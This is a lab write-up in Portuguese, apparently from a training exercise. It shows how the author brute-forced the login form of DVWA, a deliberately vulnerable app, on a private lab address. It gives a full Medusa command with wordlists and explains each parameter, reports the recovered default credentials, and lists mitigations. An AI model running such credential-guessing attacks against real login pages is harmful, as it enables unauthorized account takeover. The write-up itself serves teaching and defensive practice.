# 04 — Cenário 2: Força bruta em formulário de login web (DVWA)

**Alvo:** formulário de login do **DVWA**, no mesmo IP do laboratório.

## Passo 1 — A aplicação e a requisição
Acessei `http://192.168.56.101/dvwa/login.php` no navegador. Abri **Ferramentas de Desenvolvedor → aba Network** e submeti um login qualquer para inspecionar a requisição. Os campos enviados ao servidor são:
- `username`
- `password`
- `Login`

## Passo 2 — Reutilizar wordlists
As mesmas do Cenário 1 (`usuarios.txt`, `senhas.txt`).

## Passo 3 — Medusa (módulo HTTP / formulário)
```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt \
  -M http -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
| Parâmetro | Função |
|---|---|
| `-h` | IP do servidor |
| `-U` / `-P` | arquivos de usuários / senhas |
| `-M http` | ataque via HTTP |
| `-m PAGE:` | caminho da página de login |
| `-m FORM:` | corpo da requisição; `^USER^`/`^PASS^` são trocados por cada linha das wordlists |
| `-m 'FAIL=...'` | frase de falha; se a resposta **não** a contiver, o login é considerado válido |
| `-t 6` | 6 conexões simultâneas |

## Nota honesta sobre o DVWA (cookie + token)
- **Low:** o fluxo acima funciona direto (foi o nível usado neste lab).
- **Medium/High:** o login exige **cookie de sessão** (`PHPSESSID`) e **token anti-CSRF** (`user_token`) que muda a cada carregamento; é preciso capturar o cookie e tratar o token (Hydra com `http-post-form`, Burp Suite ou script dedicado lidam melhor).

Registro isso para **não** passar a ideia de que o comando funciona em qualquer configuração sem ajuste.

## Resultado
Credenciais válidas encontradas: **`admin` / `password`**.

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** credenciais padrão + formulário sem proteção contra automação.
- **Mitigação:** MFA, CAPTCHA após N falhas, atraso progressivo, token anti-CSRF, monitoramento de tentativas. (Completo em `06-mitigacoes.md`.)
